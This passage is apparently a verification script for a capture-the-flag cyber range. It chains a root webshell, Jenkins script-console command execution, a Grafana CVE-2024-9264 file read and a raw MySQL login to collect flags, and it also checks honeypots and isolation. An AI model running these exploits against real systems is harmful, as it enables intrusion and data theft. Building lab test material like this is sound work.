CV=$(printf '%s' "$CRUMB_JSON" | grep -o '"crumb":"[^"]*"' | cut -d'"' -f4)
CRUMB="$CF:$CV"
scriptText() {
curl -sS -b cookies -u "$AUTH" -H "$CRUMB" -X POST --data-urlencode "script=$1" "$B/scriptText"
}
HOP=__HOP__
scriptText "def p=[\"sh\",\"-c\",\"printf %s $HOP | base64 -d > /tmp/wt-hop5.sh && chmod 700 /tmp/wt-hop5.sh\"].execute();p.waitFor();println p.exitValue()" >/dev/null
OUT=$(scriptText 'def p=["sh","/tmp/wt-hop5.sh"].execute();p.waitFor();println p.text')
printf '%s' "$OUT" > coredb.out
printf '%s\n' "$OUT"
printf 'COREDB_FLAG_BEGIN\n'
printf '%s\n' "$OUT" | grep -o '[0-9a-f]\{64\}' | head -1
''',
        USER=jenkins_user,
        PASS=jenkins_password,
        HOP=inner,
    ).replace("__JENKINS_IP__", jenkins)
    output = relay_exec(script, timeout=120)
    require(
        "coredb backup_ro direct secrets SELECT denied",
        "COREDB_DIRECT_DENIED" in output,
    )
    record_flag("coredb-flag", output.split("COREDB_FLAG_BEGIN", 1)[-1], "SECURITY DEFINER backup_status_report UNION injection")


def exploit_monitor(monitor, monitor_user, monitor_password):
    query = {
        "queries": [
            {
                "refId": "A",
                "datasource": {"type": "__expr__", "uid": "__expr__"},
                "type": "sql",
                "expression": "SELECT content AS flag FROM read_text('/var/lib/grafana/monitor-flag')",
            }
        ]
    }
    script = fill(
        r'''
B="http://__MONITOR_IP__:3000"
MONITOR_USER=$(printf %s __MONITOR_USER__ | base64 -d)
MONITOR_PASS=$(printf %s __MONITOR_PASS__ | base64 -d)
PAYLOAD=$(printf %s __PAYLOAD__ | base64 -d)
CODE=$(curl -sS -u "$MONITOR_USER:$MONITOR_PASS" -H 'Content-Type: application/json' \
--data-binary "$PAYLOAD" -o response.json -w '%{http_code}' "$B/api/ds/query")
printf 'MONITOR_HTTP=%s\n' "$CODE"
printf 'MONITOR_RESPONSE_B64='
base64 < response.json | tr -d '\n'
printf '\n'
''',
        PAYLOAD=json.dumps(query, separators=(",", ":")),
        MONITOR_USER=monitor_user,
        MONITOR_PASS=monitor_password,
    ).replace("__MONITOR_IP__", monitor)
    output = relay_exec(script, timeout=30)
    monitor_status = re.search(r"MONITOR_HTTP=([0-9]+)", output)
    require(
        "Grafana authenticated SQL expression query",
        "MONITOR_HTTP=200" in output,
        f"status={monitor_status.group(1) if monitor_status else 'missing'}",
    )
    try:
        response = json.loads(decode_marker(output, "MONITOR_RESPONSE_B64"))
        value = response["results"]["A"]["frames"][0]["data"]["values"][0][0]
    except (json.JSONDecodeError, KeyError, IndexError, TypeError) as exc:
        raise WalkthroughError("invalid Grafana SQL expression response") from exc
    record_flag("monitor-flag", str(value), "Grafana 11.2.0 CVE-2024-9264")


def discover_backup_account():
    output = relay_exec(
        f"curl -fsS http://{SHARE}/docs/ops-handbook-2024.txt | base64 | tr -d '\\n'",
        timeout=30,
    )
    match = re.search(r"[A-Za-z0-9+/=]{40,}", output)
    if not match:
        raise WalkthroughError("share operations handbook unavailable")
    handbook = base64.b64decode(match.group(0)).decode(errors="replace")
    host = re.search(rf"备份服务器[^\n]*:\s*({IPV4})", handbook)
    credential = re.search(r"mysql\s+(\S+)\s*/\s*(\S+)", handbook)
    require("share handbook discloses backupdb credential", bool(host and credential))
    require("backupdb uses canonical team /24 .107 address", host.group(1) == BACKUPDB)
    return host.group(1), credential.group(1), credential.group(2)


def recv_exact(sock, length):
    data = bytearray()
    while len(data) < length:
        chunk = sock.recv(length - len(data))
        if not chunk:
            raise WalkthroughError("unexpected MySQL EOF")
        data.extend(chunk)
    return bytes(data)


def mysql_read_packet(sock):
    header = recv_exact(sock, 4)
    length = int.from_bytes(header[:3], "little")
    return header[3], recv_exact(sock, length)


def mysql_write_packet(sock, sequence, payload):
    sock.sendall(len(payload).to_bytes(3, "little") + bytes([sequence]) + payload)


def mysql_native_token(password, seed):
    first = hashlib.sha1(password.encode()).digest()
    second = hashlib.sha1(first).digest()
    scramble = hashlib.sha1(seed + second).digest()
    return bytes(left ^ right for left, right in zip(first, scramble))


def mysql_error(payload):
    if payload.startswith(b"\xff"):
        code = int.from_bytes(payload[1:3], "little")
        raise WalkthroughError(f"MySQL error {code}")


def mysql_fake_flag(host, user, password):
    with socket.create_connection((host, 3306), timeout=10) as sock:
        sock.settimeout(10)
        _, handshake = mysql_read_packet(sock)
        if not handshake or handshake[0] == 0xFF:
            mysql_error(handshake)
            raise WalkthroughError("invalid MySQL handshake")
        nul = handshake.index(b"\x00", 1)
        pos = nul + 1 + 4
        seed = handshake[pos:pos + 8]
        pos += 9
        capabilities = int.from_bytes(handshake[pos:pos + 2], "little")
        pos += 2
        if len(handshake) > pos + 13:
            pos += 3
            capabilities |= int.from_bytes(handshake[pos:pos + 2], "little") << 16
            pos += 2
            auth_length = handshake[pos]
            pos += 11
            seed += handshake[pos:pos + max(13, auth_length - 8)].rstrip(b"\x00")
        flags = 0x00001 | 0x00004 | 0x00008 | 0x00200 | 0x02000 | 0x08000 | 0x80000
        flags &= capabilities | 0x00200 | 0x08000
        token = mysql_native_token(password, seed[:20])
        login = struct.pack("<IIB", flags, 16 * 1024 * 1024, 33) + b"\x00" * 23
        login += user.encode() + b"\x00" + bytes([len(token)]) + token + b"backup\x00mysql_native_password\x00"
        mysql_write_packet(sock, 1, login)
        sequence, response = mysql_read_packet(sock)
        if response.startswith(b"\xfe") and len(response) > 9:
            parts = response[1:].split(b"\x00", 1)
            seed = parts[1].rstrip(b"\x00")
            mysql_write_packet(sock, sequence + 1, mysql_native_token(password, seed[:20]))
            _, response = mysql_read_packet(sock)
        mysql_error(response)
        if not response.startswith(b"\x00"):
            raise WalkthroughError("MySQL authentication rejected")
        mysql_write_packet(sock, 0, b"\x03SELECT value FROM flag")
        _, response = mysql_read_packet(sock)
        mysql_error(response)
        if not response or response[0] != 1:
            raise WalkthroughError("unexpected MySQL query response")
        mysql_read_packet(sock)
        mysql_read_packet(sock)
        rows = []
        while True:
            _, row = mysql_read_packet(sock)
            mysql_error(row)
            if row.startswith(b"\xfe") and len(row) < 9:
                break
            rows.append(row)
        return expect_hex64(b"".join(rows).decode(errors="replace"))


def verify_honeypots():
    status, body = http(BLOG, 80, "GET", "/")
    require("blog Drupal 7 honeypot reachable", status == 200 and "Drupal 7" in body)
    status, fake_page = http(BLOG, 80, "GET", "/FLAG-2023-BACKUP.txt")
    fake_blog = expect_hex64(fake_page)
    require("blog fake flag present", status == 200 and fake_blog is not None)
    require("blog fake flag is not a real flag", fake_blog not in FLAGS.values())
    host, user, password = discover_backup_account()
    fake_backup = mysql_fake_flag(host, user, password)
    require("backupdb weak login and fake flag query", fake_backup is not None)
    require("backupdb fake flag is not a real flag", fake_backup not in FLAGS.values())


def verify_entry_isolation(team_base):
    targets = [
        ("api:8080", API, 8080),
        ("blogdb:3306", BLOGDB, 3306),
        ("devrelay:22", DEVRELAY, 22),
        ("jumphost:22", team_base + ".138", 22),
        ("coredb:5432", team_base + ".139", 5432),
    ]
    for label, host, port in targets:
        step(f"entry cannot TCP connect to {label}", not tcp_open(host, port))


def run():
    global PORTAL, API, BLOG, BLOGDB, SHARE, BACKUPDB, DEVRELAY
    if len(sys.argv) != 2:
        print("usage: python3 verify_walkthrough.py <portal_ip>", file=sys.stderr)
        return 2
    try:
        address = ipaddress.IPv4Address(sys.argv[1])
    except ipaddress.AddressValueError:
        print("portal_ip must be an IPv4 address", file=sys.stderr)
        return 2
    PORTAL = str(address)
    octets = PORTAL.split(".")
    if octets[3] != "10":
        print("portal_ip must be the team /24 .10 address", file=sys.stderr)
        return 2
    team_base = ".".join(octets[:3])
    API = team_base + ".11"
    BLOG = team_base + ".234"
    BLOGDB = team_base + ".235"
    SHARE = team_base + ".44"
    BACKUPDB = team_base + ".107"
    DEVRELAY = team_base + ".14"
    try:
        verify_entry_isolation(team_base)
        status, body = http(PORTAL, 80, "GET", "/")
        require("portal reachable", status == 200 and "杉数" in body, f"HTTP {status}")
        status, script = http(PORTAL, 80, "GET", "/static/app.js")
        require("portal JS discloses internal API", status == 200 and "/internal/api/v2/" in script)
        upload_webshell()
        identity = api_exec("id")
        require("API webshell root RCE", "uid=0" in identity)
        record_flag("portal-flag", api_exec("cat /opt/cyberfield/portal-flag"), "API root read")
        _, forum, monitor, user, password, forumdb, db_password, monitor_user, monitor_password = discover_api_artifacts()
        api_denied = [
            ("forum:80", forum, 80),
            ("gitea:3000", team_base + ".74", 3000),
            ("jenkins:8080", team_base + ".75", 8080),
            ("monitor:3000", monitor, 3000),
            ("devrelay:22 directly", team_base + ".14", 22),
            ("jumphost:22", team_base + ".138", 22),
            ("coredb:5432", team_base + ".139", 5432),
        ]
        for label, host, port in api_denied:
            require(f"API cannot TCP connect to {label}", not api_tcp(host, port))
        verify_relay(forum, monitor)
        gitea, repo = forum_recon(forum, user, password)
        require("devrelay cannot use gitea:8080", not relay_tcp(gitea, 8080))
        require("devrelay cannot use jenkins:3000", not relay_tcp(team_base + ".75", 3000))
        gitea_admin_user, gitea_admin_password = exploit_forum(forum, forumdb, db_password, user, password, gitea)
        jenkins, jenkins_user, jenkins_password = exploit_gitea(
            gitea, repo, user, password, gitea_admin_user, gitea_admin_password
        )
        backup_notes, jenkins_admin_user, jenkins_admin_password = exploit_jenkins(
            jenkins, jenkins_user, jenkins_password
        )
        core_account = parse_backup_account(backup_notes)
        require("backup file identifies canonical jumphost/coredb", core_account["jump_host"] == team_base + ".138" and core_account["core_host"] == team_base + ".139")
        exploit_coredb(jenkins, jenkins_admin_user, jenkins_admin_password, core_account)
        exploit_monitor(monitor, monitor_user, monitor_password)
        verify_honeypots()
    except (WalkthroughError, OSError, ValueError, KeyError) as exc:
        step("walkthrough execution", False, exc)
    except Exception as exc:
        step("walkthrough execution", False, f"{type(exc).__name__}: {exc}")
    values = [FLAGS.get(name) for name in FLAG_NAMES]
    valid = (
        set(FLAGS) == set(FLAG_NAMES)
        and len(FLAGS) == 7
        and all(value is not None and HEX64.fullmatch(value) for value in values)
        and len(set(values)) == 7
    )
    step("all seven exact flags are distinct 64-hex values", valid)
    print("FLAG_STATUS " + " ".join(f"{name}={'OK' if FLAGS[name] else 'MISSING'}" for name in FLAG_NAMES), flush=True)
    print("FLAGS_JSON " + json.dumps(FLAGS, sort_keys=True), flush=True)
    failures = [name for name, ok in RESULTS if not ok]
    print(f"SUMMARY total={len(RESULTS)} pass={len(RESULTS) - len(failures)} fail={len(failures)}", flush=True)
    for name in failures:
        print(f"FAILED {name}", flush=True)
    return 1 if failures else 0


if __name__ == "__main__":
    sys.exit(run())
